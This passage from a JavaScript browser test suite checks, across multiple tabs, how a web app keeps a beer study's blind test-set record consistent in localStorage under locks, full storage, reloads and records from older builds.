    const d = watch(await ctx.newPage(), "d");
    await go(d, `${origin}/?lv=4`);
    check(
      "housekeeping latest: a Lock held while storage was full, retried after another tab's later Blind: its entry is merged, the record stays blind",
      [failed, await beerRecord(d), await d.textContent("#tile-rmsep")],
      [0, { blind: true, revealed: false, locked: 1 }, "hidden"],
    );
    await ctx.close();
  }
}

// Housekeeping, fourth review: one rule for the blind state of a record and
// of what a page shows. A change that hides always applies; a change that
// reveals applies only if no other page changed the blind state since
// (blindGen, which log entries never bump); this page's own queued changes
// apply in order; what a page shows follows the store with its owed changes.
{
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping rule ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping rule ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const beerRecord = (target) => target.evaluate(() => {
    const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null");
    const count = (how) => record.exposures.filter((e) => e.how === how).length;
    return record && { blind: record.blind, revealed: record.revealed, locked: count("locked"), seen: count("seen after locking"), script: count("script run while blind (a script can read test results)") };
  });
  const shows = async (target) => ({ revealed: (await target.evaluate(() => globalThis.patworksPage.state())).revealed, rmsep: await target.textContent("#tile-rmsep") });
  const csv = [
    ["id", "role", "extract (% Plato)", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i], ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i], ...row].join(",")),
  ].join("\n") + "\n";
  // (Through the element handle: the page stays busy while another page holds the record's lock.)
  const openCsv = async (target) => {
    await (await target.$("#spectra-open")).setInputFiles({ name: "copy.csv", mimeType: "text/csv", buffer: Buffer.from(csv) });
    await target.waitForFunction(() => /^Opened copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
  };
  const back = async (target) => {
    await target.locator("#study-beer").tap();
    await target.waitForTimeout(1000);
    await idle(target);
  };
  const fresh = () => browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block" });
  // A page holding beer's record lock until released (as a tab mid-write would); it writes only once it has the lock, as a tab does.
  const holderOf = async (ctx) => {
    const holder = await ctx.newPage();
    await holder.goto(`${origin}/sw.js`);
    await holder.evaluate(() => new Promise((held) => {
      navigator.locks.request("patworks-online:beer", () => (held(), new Promise((resolve) => (window.__release = resolve))));
    }));
    return holder;
  };
  const release = async (holder, target) => {
    await holder.evaluate(() => window.__release());
    await target.waitForTimeout(1500);
    await idle(target);
  };
  // Another page's write of beer's record while the lock is held: `change` of the blind state (blindGen bumped), or none (version only).
  const foreignWrite = (holder, change = null) => holder.evaluate((c) => {
    const key = "patworks-online:beer:logs:v4";
    const record = JSON.parse(localStorage.getItem(key));
    localStorage.setItem(key, JSON.stringify({ ...record, version: (record.version ?? 0) + 1, ...(c ? { ...c, blindGen: (record.blindGen ?? 0) + 1 } : {}) }));
  }, change);
  const lockedBeer = async (ctx) => {
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    return a;
  };
  const results = [];
  const record = (label, actual, wanted) => {
    results.push(label);
    check(`housekeeping rule: ${label}`, actual, wanted);
  };

  // 1. Hiding always applies: A's Blind again, then another page switches blind mode off (a blind change): A's hide still wins.
  {
    const ctx = await fresh();
    const a = await lockedBeer(ctx);
    const holder = await holderOf(ctx);
    await a.evaluate(() => document.getElementById("reblind").click());
    await foreignWrite(holder, { blind: false, revealed: false });
    await openCsv(a);
    await release(holder, a);
    record("a Blind again written after another page's later blind change still hides", await beerRecord(a), { blind: true, revealed: false, locked: 1, seen: 0, script: 0 });
    await ctx.close();
  }
  // 2. Log-only writes cancel nothing: A's Blind again after another page's version-only write (v1-N1, r12c) hides; A back on beer is hidden.
  {
    const ctx = await fresh();
    const a = await lockedBeer(ctx);
    const holder = await holderOf(ctx);
    await a.evaluate(() => document.getElementById("reblind").click());
    await openCsv(a);
    await foreignWrite(holder);
    await release(holder, a);
    const stored = await beerRecord(a);
    await back(a);
    record("a Blind again after another page's log-only write hides, also on return (v1-N1)", [stored, await shows(a)], [{ blind: true, revealed: false, locked: 1, seen: 0, script: 0 }, { revealed: false, rmsep: "hidden" }]);
    await ctx.close();
  }
  // 3. A real page's log-only write (an exclusion) queued before A's Lock: the Lock applies (r9).
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    await b.evaluate(() => (document.getElementById("curation-form-panel").open = true));
    const holder = await holderOf(ctx);
    await b.selectOption("#exclude-id", "C7");
    await b.evaluate(() => document.getElementById("exclude-id-button").click());
    await a.waitForTimeout(200);
    await a.evaluate(() => document.getElementById("reveal").click());
    await openCsv(a);
    await release(holder, a);
    await idle(b);
    // (B then takes the Lock on and shows its own model's results: logged as seen there.)
    const { blind, revealed, locked } = await beerRecord(a);
    record("another page's exclusion (log entries only) queued before a Lock does not cancel it (r9)", { blind, revealed, locked, bShows: (await shows(b)).revealed }, { blind: true, revealed: true, locked: 1, bShows: true });
    await ctx.close();
  }
  // 4. A reveal is blocked by another page's blind change made after it (a Blind again), not undone later.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const holder = await holderOf(ctx);
    await a.evaluate(() => document.getElementById("reveal").click());
    await foreignWrite(holder, { blind: true, revealed: false });
    await openCsv(a);
    await release(holder, a);
    record("a Lock is not written over another page's later blind change", await beerRecord(a), { blind: true, revealed: false, locked: 1, seen: 0, script: 0 });
    await ctx.close();
  }
  // 5. This page's own consecutive changes apply in order: Blind again, then Lock, both queued: the Lock (the latest) wins; Lock then Blind again: hidden.
  for (const [order, wanted] of [[["reblind", "reveal"], true], [["reveal", "reblind"], false]]) {
    const ctx = await fresh();
    const a = await lockedBeer(ctx);
    if (order[0] === "reveal") {
      await a.locator("#reblind").tap();
    }
    const holder = await holderOf(ctx);
    for (const id of order) {
      await a.evaluate((i) => document.getElementById(i).click(), id);
      await a.waitForTimeout(200);
    }
    await openCsv(a);
    await release(holder, a);
    record(`this page's own queued ${order.join(" then ")} apply in order`, (await beerRecord(a)).revealed, wanted);
    await ctx.close();
  }
  // 6. No record yet (null base, v1-N2): blind on, then Lock, queued: the Lock applies.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    const holder = await holderOf(ctx);
    await a.evaluate(() => {
      const box = document.getElementById("blind");
      box.checked = true;
      box.dispatchEvent(new Event("change"));
    });
    await a.waitForTimeout(300);
    await a.evaluate(() => document.getElementById("reveal").click());
    await openCsv(a);
    await release(holder, a);
    record("with no record yet, blind on then Lock, queued: the Lock applies (v1-N2)", await beerRecord(a), { blind: true, revealed: true, locked: 1, seen: 0, script: 0 });
    await ctx.close();
  }
  // 7. A Lock whose write failed (storage full), then another page's blind off and on, then Back to beer: hidden, nothing seen (v1-N3, q9).
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    const holder = await holderOf(ctx);
    await a.evaluate(() => document.getElementById("reveal").click());
    await openCsv(a);
    await holder.evaluate(() => {
      let n = 0;
      for (let size = 1 << 20; size >= 16; size >>= 1) {
        for (;;) {
          try {
            localStorage.setItem(`filler${n++}`, "x".repeat(size));
          } catch {
            break;
          }
        }
      }
      window.__release();
    });
    await a.waitForTimeout(1000);
    await idle(a);
    await holder.evaluate(() => {
      for (const key of Object.keys(localStorage)) if (key.startsWith("filler")) localStorage.removeItem(key);
    });
    await b.locator("#blind").uncheck();
    await b.locator("#blind").check();
    await b.waitForTimeout(500);
    await back(a);
    record("a failed Lock, then another page's blind off and on, then Back to beer: hidden, nothing logged as seen (v1-N3)", [await shows(a), await beerRecord(a)], [{ revealed: false, rmsep: "hidden" }, { blind: true, revealed: false, locked: 1, seen: 0, script: 0 }]);
    await ctx.close();
  }
  // 8. This page's own Blind again that could not be stored (writes refused), leave, room again, come back: still hidden (v2-N1, q1b).
  {
    const ctx = await fresh();
    const a = await lockedBeer(ctx);
    const full = (on) => a.evaluate((value) => {
      if (!window.__setItem) {
        window.__setItem = Storage.prototype.setItem;
        Storage.prototype.setItem = function (k, v) {
          if (window.__full) throw new DOMException("full", "QuotaExceededError");
          return window.__setItem.call(this, k, v);
        };
      }
      window.__full = value;
    }, on);
    await full(true);
    await a.locator("#reblind").tap();
    await openCsv(a);
    await idle(a);
    await full(false);
    await back(a);
    record("this page's own Blind again that could not be stored stays hidden after leaving and coming back (v2-N1)", [await shows(a), await beerRecord(a)], [{ revealed: false, rmsep: "hidden" }, { blind: true, revealed: false, locked: 1, seen: 0, script: 0 }]);
    await ctx.close();
  }
  // 9. A page that shows beer follows another page's Blind again, and its next write keeps it (v1-N6, r13).
  {
    const ctx = await fresh();
    const a = await lockedBeer(ctx);
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    await b.locator("#reblind").tap();
    await a.waitForTimeout(800);
    await idle(a);
    const followed = await shows(a);
    await a.evaluate(() => (document.getElementById("curation-form-panel").open = true));
    await a.selectOption("#exclude-id", "C7");
    await a.locator("#exclude-id-button").tap();
    await a.waitForTimeout(800);
    await idle(a);
    record("a page showing beer takes another page's Blind again, and its next write keeps it (v1-N6)", [followed, await shows(a), await beerRecord(a)], [{ revealed: false, rmsep: "hidden" }, { revealed: false, rmsep: "hidden" }, { blind: true, revealed: false, locked: 1, seen: 0, script: 0 }]);
    await ctx.close();
  }
  // 10. Beer locked here and left; another page blinds it again; a script run here is logged against beer (v2-N4, q11).
  {
    const ctx = await fresh();
    const a = await lockedBeer(ctx);
    await openCsv(a);
    await idle(a);
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    await b.locator("#reblind").tap();
    await a.waitForTimeout(800);
    await a.evaluate(() => {
      document.getElementById("script").value = "print(1);";
      document.getElementById("script").dispatchEvent(new Event("input"));
    });
    await a.locator("#script-run").tap();
    await a.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
    await a.waitForTimeout(500);
    record("a script run after another page blinded beer again is logged against beer (v2-N4)", (await beerRecord(a)).script, 1);
    await ctx.close();
  }
}

// Housekeeping, fifth review: every write that decides a blind change bumps
// blindGen (no ABA); a blind file's blind state is owed like any other
// change; a tab of an earlier build stops at this build's records, and a
// record it wrote cannot pass a stale reveal; owed changes survive a reload
// (sessionStorage); a script's off-screen log entry waits for the lock.
{
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping aba ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping aba ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const beerRecord = (target) => target.evaluate(() => {
    const record = JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null");
    return record && { blind: record.blind, revealed: record.revealed };
  });
  const rawBeer = (target) => target.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null"));
  const shows = async (target) => ({ revealed: (await target.evaluate(() => globalThis.patworksPage.state())).revealed, rmsep: await target.textContent("#tile-rmsep") });
  const fresh = (options = {}) => browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block", ...options });
  const holderOf = async (ctx) => {
    const holder = await ctx.newPage();
    await holder.goto(`${origin}/sw.js`);
    await holder.evaluate(() => new Promise((held) => {
      navigator.locks.request("patworks-online:beer", () => (held(), new Promise((resolve) => (window.__release = resolve))));
    }));
    return holder;
  };
  const release = async (holder, ...targets) => {
    await holder.evaluate(() => window.__release());
    await targets[0].waitForTimeout(2000);
    for (const target of targets) await idle(target);
  };
  const click = (target, id) => target.evaluate((i) => document.getElementById(i).click(), id);
  const setBlind = (target, on) => target.evaluate((value) => {
    const box = document.getElementById("blind");
    box.checked = value;
    box.dispatchEvent(new Event("change"));
  }, on);
  // This tab's localStorage writes refused (as when storage is full); sessionStorage keeps working.
  const refusing = (ctx) => ctx.addInitScript(() => {
    // (Still refused after a reload while this tab's test flag says so.)
    window.__full = sessionStorage.getItem("test:storage-full") === "1";
    const original = Storage.prototype.setItem;
    Storage.prototype.setItem = function (key, value) {
      if (this === window.localStorage && window.__full) throw new DOMException("full", "QuotaExceededError");
      return original.call(this, key, value);
    };
  });
  const newTab = async (ctx) => {
    const d = watch(await ctx.newPage(), "d");
    await go(d, `${origin}/?lv=4`);
    return shows(d);
  };
  const hidden = { revealed: false, rmsep: "hidden" };

  // 1. ABA: beer hidden; B's Lock, A's Lock, B's Blind again, all queued behind the lock. B's two changes land in one
  // write that leaves the record hidden; A's older Lock must not reveal after it.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    const holder = await holderOf(ctx);
    await click(b, "reveal");
    await b.waitForTimeout(300);
    await click(a, "reveal");
    await a.waitForTimeout(300);
    await click(b, "reblind");
    await release(holder, a, b);
    check("housekeeping aba: B's Lock and Blind again written together onto a hidden record: A's older Lock does not reveal after them", [await beerRecord(a), await shows(a), await shows(b), await newTab(ctx)], [{ blind: true, revealed: false }, hidden, hidden, hidden]);
    await ctx.close();
  }
  // 2. ABA by an off and on that cancel in one write: A's Lock was refused (owed); B switches blind off and on behind the lock.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    await a.evaluate(() => (window.__full = true));
    await click(a, "reveal");
    await a.waitForTimeout(500);
    const holder = await holderOf(ctx);
    await setBlind(b, false);
    await b.waitForTimeout(300);
    await setBlind(b, true);
    await release(holder, b);
    await a.evaluate(() => (window.__full = false));
    await a.selectOption("#lv", "5");
    await a.waitForTimeout(1200);
    await idle(a);
    check("housekeeping aba: another tab's blind off and on in one write block an older owed Lock", [await beerRecord(a), await shows(a), await shows(b), await newTab(ctx)], [{ blind: true, revealed: false }, hidden, hidden, hidden]);
    await ctx.close();
  }
  // 3. A saved analysis made blind, opened over a record that is not hidden (blind mode off), over a locked one, and without a record.
  {
    const ctx = await fresh({ acceptDownloads: true });
    const s = watch(await ctx.newPage(), "save");
    await go(s, `${origin}/?blind=1&lv=4`);
    const [file] = await Promise.all([s.waitForEvent("download"), s.locator("#analysis-save").tap()]);
    const blindFile = await readFile(await file.path(), "utf8");
    await ctx.close();
    for (const [label, prepare] of [
      ["blind mode off", async (p) => {
        await p.locator("#blind").check();
        await p.locator("#blind").uncheck();
      }],
      ["locked", async (p) => {
        await p.locator("#blind").check();
        await p.locator("#reveal").tap();
      }],
      ["no record", async () => {}],
    ]) {
      const c = await fresh();
      const p = watch(await c.newPage(), `open ${label}`);
      await go(p, `${origin}/?lv=4`);
      await prepare(p);
      const seenOf = async () => ((await rawBeer(p))?.exposures ?? []).filter((e) => /^seen/.test(e.how)).length;
      const seenBefore = await seenOf();
      await p.setInputFiles("#analysis-open", { name: "blind.json", mimeType: "application/json", buffer: Buffer.from(blindFile) });
      await p.waitForFunction(() => /^Opened blind\.json/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
      await idle(p);
      await p.selectOption("#lv", "5");
      await idle(p);
// (Only the person takes a lock back: over a locked record, models not seen here are held back, and the locked one opens in a new tab.)
      if (label === "locked") check("housekeeping aba: a blind saved analysis opened over a locked beer record leaves it locked, holds back a model not seen here (nothing more seen), and a new tab shows the locked model", [await beerRecord(p), await shows(p), (await seenOf()) - seenBefore, await newTab(c)], [{ blind: true, revealed: true }, { revealed: true, rmsep: "hidden" }, 0, { revealed: true, rmsep: "0.792" }]);
      else check(`housekeeping aba: a blind saved analysis opened over a beer record (${label}) makes it blind and hidden, and keeps it so (nothing more seen)`, [await beerRecord(p), await shows(p), (await seenOf()) - seenBefore, await newTab(c)], [{ blind: true, revealed: false }, hidden, 0, hidden]);
      await c.close();
    }
  }
  // 4. A record written by an earlier build (no blindGen) after this page's Lock: the Lock does not reveal over it.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const holder = await holderOf(ctx);
    // The record as an earlier build leaves it (no blindGen), before the Lock.
    await holder.evaluate(() => {
      const key = "patworks-online:beer:logs:v4";
      const { blindGen, ...record } = JSON.parse(localStorage.getItem(key));
      localStorage.setItem(key, JSON.stringify({ ...record, schema: 4 }));
    });
    await a.waitForTimeout(300);
    await click(a, "reveal");
    // That build's tab, still open, locks and blinds again: hidden, no blindGen, its version moved.
    await holder.evaluate(() => {
      const key = "patworks-online:beer:logs:v4";
      const record = JSON.parse(localStorage.getItem(key));
      localStorage.setItem(key, JSON.stringify({ ...record, version: (record.version ?? 0) + 2, blind: true, revealed: false }));
    });
    await release(holder, a);
    check("housekeeping aba: a record an earlier build wrote after this page's Lock (no blindGen) is not revealed by it", [await beerRecord(a), await shows(a)], [{ blind: true, revealed: false }, hidden]);
    await ctx.close();
  }
  // 5. A tab of an earlier build (the page before the split card, schema 4) opened next to this build's records stops at once.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const before = JSON.stringify(await rawBeer(a));
    const old = await ctx.newPage();
    const reachable = (await old.goto(`${origin}/old-page/`)).ok();
    if (!reachable && process.env.CI) check(`housekeeping aba: the page of commit ${OLD_PAGE_COMMIT} is available from git`, false, true);
    else if (reachable) {
      await old.waitForFunction(() => globalThis.patworksPage && !document.getElementById("outdated").hidden, null, { timeout: 30000 }).catch(() => {});
      await old.waitForTimeout(1000);
      check("housekeeping aba: a tab of an earlier build reads this build's record, takes itself as outdated and writes nothing", [await old.isVisible("#outdated"), JSON.stringify(await rawBeer(a)) === before, (await rawBeer(a)).schema], [true, true, 5]);
    }
    await ctx.close();
  }
  // 6. A Blind again whose write was refused survives a reload of the tab (sessionStorage), and the page says it is not stored.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await a.evaluate(() => (window.__full = true));
    await a.locator("#reblind").tap();
    await a.waitForTimeout(500);
    const warning = await a.textContent("#storage-warning");
    const storedThen = await beerRecord(a);
    await go(a, `${origin}/?lv=4`);
    await a.waitForTimeout(800);
    await idle(a);
    check(
      "housekeeping aba: a refused Blind again is said to be not stored, and after a reload the tab still hides and stores it",
      [/the test set is kept hidden in this tab, but that is not stored yet; a reload keeps it, closing the tab forgets it/.test(warning), storedThen, await shows(a), await beerRecord(a), await newTab(ctx)],
      [true, { blind: true, revealed: true }, hidden, { blind: true, revealed: false }, hidden],
    );
    await ctx.close();
  }
  // 6b. The same with the storage still full after the reload: hidden, and stored by the first fit once there is room.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await a.evaluate(() => {
      sessionStorage.setItem("test:storage-full", "1");
      window.__full = true;
    });
    await a.locator("#reblind").tap();
    await a.waitForTimeout(500);
    await go(a, `${origin}/?lv=4`);
    await a.waitForTimeout(500);
    const afterReload = [await shows(a), await beerRecord(a)];
    await a.evaluate(() => {
      sessionStorage.removeItem("test:storage-full");
      window.__full = false;
    });
    await a.selectOption("#lv", "5");
    await a.waitForTimeout(800);
    await idle(a);
    check(
      "housekeeping aba: a refused Blind again, reloaded while storage is still full: hidden, then stored by the next fit once there is room",
      [...afterReload, await beerRecord(a), await newTab(ctx)],
      [hidden, { blind: true, revealed: true }, { blind: true, revealed: false }, hidden],
    );
    await ctx.close();
  }
  // 7. A script run while beer is blind off screen logs against beer at once (not behind another tab's lock), from the
  // record read afresh, adding only its own entry: a summary made meanwhile elsewhere is not undone.
  {
    const ctx = await fresh();
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await a.locator("#reblind").tap();
    const csv = [
      ["id", "role", "extract (% Plato)", ...beerJson.axis].join(","),
      ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i], ...row].join(",")),
      ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i], ...row].join(",")),
    ].join("\n") + "\n";
    await a.setInputFiles("#spectra-open", { name: "copy.csv", mimeType: "text/csv", buffer: Buffer.from(csv) });
    await a.waitForFunction(() => /^Opened copy\.csv/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
    await idle(a);
    const holder = await holderOf(ctx);
    // Another tab summarises beer's log in beer's lock (a new generation, the old entries replaced).
    await holder.evaluate(() => {
      const key = "patworks-online:beer:logs:v4";
      const record = JSON.parse(localStorage.getItem(key));
      localStorage.setItem(key, JSON.stringify({ ...record, generation: (record.generation ?? 0) + 1, version: (record.version ?? 0) + 1, exposures: [] }));
    });
    await a.waitForTimeout(300);
    await a.evaluate(() => {
      document.getElementById("script").value = "print(1);";
      document.getElementById("script").dispatchEvent(new Event("input"));
      document.getElementById("script-run").click();
    });
    await a.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
    await a.waitForTimeout(500);
    const stored = await rawBeer(a);
    await holder.evaluate(() => window.__release());
    check(
      "housekeeping aba: a script's log entry for beer off screen is stored at once, with only its own entry over another tab's summary",
      [stored.exposures.map((e) => e.how), stored.blind, stored.revealed],
      [["script run while blind (a script can read test results)"], true, false],
    );
    await ctx.close();
  }
}

// Housekeeping, sixth review: only hides are kept across a reload (also in
// a duplicated tab); a write of log entries does not stamp blindGen on an
// earlier build's record; a hide over a hidden record is written (bumps
// blindGen) before an older Lock; a refused blind file owes nothing; the
// storage warning says hidden only when the page is; an outdated tab keeps
// its owed hide.
{
  const go = async (target, url) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && /\n\(\{ [^}]* \}\);$/.test(document.getElementById("code").textContent));
    await idle(target);
  };
  const watch = (target, label) => {
    target.on("console", (message) => message.type() === "error" && errors.push(`housekeeping final ${label}: ${message.text()}`));
    target.on("pageerror", (error) => errors.push(`housekeeping final ${label}: ${error.message}`));
    target.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
    return target;
  };
  const rawBeer = (target) => target.evaluate(() => JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4") ?? "null"));
  const beerRecord = async (target) => {
    const record = await rawBeer(target);
    return record && { blind: record.blind, revealed: record.revealed };
  };
  const seenWithout = async (target) => ((await rawBeer(target))?.exposures ?? []).filter((e) => e.how === "seen without locking").length;
  const shows = async (target) => ({ revealed: (await target.evaluate(() => globalThis.patworksPage.state())).revealed, rmsep: await target.textContent("#tile-rmsep") });
  const hidden = { revealed: false, rmsep: "hidden" };
  const fresh = (options = {}) => browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true, serviceWorkers: "block", ...options });
  const click = (target, id) => target.evaluate((i) => document.getElementById(i).click(), id);
  // This tab's localStorage writes refused while window.__full (or its sessionStorage flag, across a reload).
  const refusing = (ctx) => ctx.addInitScript(() => {
    window.__full = sessionStorage.getItem("test:storage-full") === "1";
    const original = Storage.prototype.setItem;
    Storage.prototype.setItem = function (key, value) {
      if (this === window.localStorage && window.__full) throw new DOMException("full", "QuotaExceededError");
      return original.call(this, key, value);
    };
  });
  const setFull = (target, on) => target.evaluate((value) => {
    window.__full = value;
    if (value) sessionStorage.setItem("test:storage-full", "1");
    else sessionStorage.removeItem("test:storage-full");
  }, on);
  const newTab = async (ctx) => {
    const d = watch(await ctx.newPage(), "d");
    await go(d, `${origin}/?lv=4`);
    return shows(d);
  };
  const owedKept = (target) => target.evaluate(() => sessionStorage.getItem("patworks-online:owed-blind:v1"));

  // 1. A refused Lock is not kept across a reload: the reloaded tab is hidden and logs nothing as seen.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await setFull(a, true);
    await click(a, "reveal");
    await a.waitForTimeout(500);
    const kept = await owedKept(a);
    await go(a, `${origin}/?lv=4`);
    await a.waitForTimeout(500);
    const afterReload = await shows(a);
    await setFull(a, false);
    await a.selectOption("#lv", "5");
    await a.waitForTimeout(800);
    await idle(a);
    check("housekeeping final: a refused Lock is not kept for a reload: the tab comes back hidden, nothing seen, the record hidden", [kept, afterReload, await shows(a), await beerRecord(a), await seenWithout(a)], [null, hidden, hidden, { blind: true, revealed: false }, 0]);
    await ctx.close();
  }
  // 2. A duplicated tab (it copies sessionStorage) after a refused Lock: it does not reveal; after a refused Blind again it hides.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await setFull(a, true);
    await click(a, "reblind");
    await a.waitForTimeout(300);
    await click(a, "reveal");
    await a.waitForTimeout(500);
    // A's queue: Blind again, then Lock (both refused); the copy holds the hide only.
    const copied = await owedKept(a);
    const dup = watch(await ctx.newPage(), "dup");
    await dup.addInitScript((value) => {
      if (!sessionStorage.getItem("test:dup")) {
        if (value) sessionStorage.setItem("patworks-online:owed-blind:v1", value);
        sessionStorage.setItem("test:dup", "1");
      }
    }, copied);
    await go(dup, `${origin}/?lv=4`);
    await dup.waitForTimeout(800);
    await idle(dup);
    check(
      "housekeeping final: a duplicated tab copies only the hide of a refused Blind again then Lock: it hides, logs nothing as seen without locking",
      [Object.values(JSON.parse(copied ?? "{}")).flat().map((c) => c.target), await shows(dup), await beerRecord(dup), await seenWithout(dup)],
      [[{ blind: true, revealed: false }], hidden, { blind: true, revealed: false }, 0],
    );
    await ctx.close();
  }
  // 3. An earlier build's record (no blindGen): this build's write of log entries alone keeps it without blindGen,
  // so a Lock owed over it is still refused after an earlier-build hide.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    const b = watch(await ctx.newPage(), "b");
    await go(b, `${origin}/?lv=4`);
    const old = (record) => {
      const { blindGen, ...rest } = record;
      return { ...rest, schema: 4 };
    };
    await b.evaluate((rec) => localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify(rec)), old(await rawBeer(b)));
    await a.waitForTimeout(300);
    await setFull(a, true);
    await click(a, "reveal");
    await a.waitForTimeout(300);
    // The earlier build's tab locks and blinds again (version +2, no blindGen).
    const now = await rawBeer(b);
    await b.evaluate((rec) => localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify(rec)), { ...now, version: (now.version ?? 0) + 2, blind: true, revealed: false });
    await b.waitForTimeout(300);
    // This build's tab writes log entries only (a script run while blind).
    await b.evaluate(() => {
      document.getElementById("script").value = "print(1);";
      document.getElementById("script").dispatchEvent(new Event("input"));
      document.getElementById("script-run").click();
    });
    await b.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
    await b.waitForTimeout(500);
    const afterLog = await rawBeer(b);
    await setFull(a, false);
    await a.selectOption("#lv", "5");
    await a.waitForTimeout(800);
    await idle(a);
    check(
      "housekeeping final: a log-only write keeps an earlier build's record without blindGen, and a Lock owed over it stays refused",
      ["blindGen" in afterLog, afterLog.exposures.some((e) => /^script run while blind/.test(e.how)), await beerRecord(a), await shows(a), await newTab(ctx)],
      [false, true, { blind: true, revealed: false }, hidden, hidden],
    );
    await ctx.close();
  }
  // 4. A hide over a record already hidden, with no log entry (a tab opened with ?blind=1), is written and bumps blindGen: an older refused Lock then stays refused.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const d = watch(await ctx.newPage(), "d");
    await go(d, `${origin}/?lv=4`);
    await d.locator("#blind").check();
    await setFull(d, true);
    await click(d, "reveal");
    await d.waitForTimeout(300);
    const genBefore = (await rawBeer(d)).blindGen;
    const e = watch(await ctx.newPage(), "e");
    await go(e, `${origin}/?blind=1&lv=4`);
    await e.waitForTimeout(500);
    const genAfter = (await rawBeer(e)).blindGen;
    await setFull(d, false);
    await d.selectOption("#lv", "5");
    await d.waitForTimeout(800);
    await idle(d);
    check(
      "housekeeping final: a ?blind=1 tab's hide over a hidden record is written (blindGen bumped), so an older refused Lock does not reveal",
      [genAfter > genBefore, await beerRecord(d), await shows(d), await shows(e), await newTab(ctx)],
      [true, { blind: true, revealed: false }, hidden, hidden, hidden],
    );
    await ctx.close();
  }
  // 5. A blind saved analysis refused (storage full) on a page with blind mode off owes nothing: after room, nothing changed.
  {
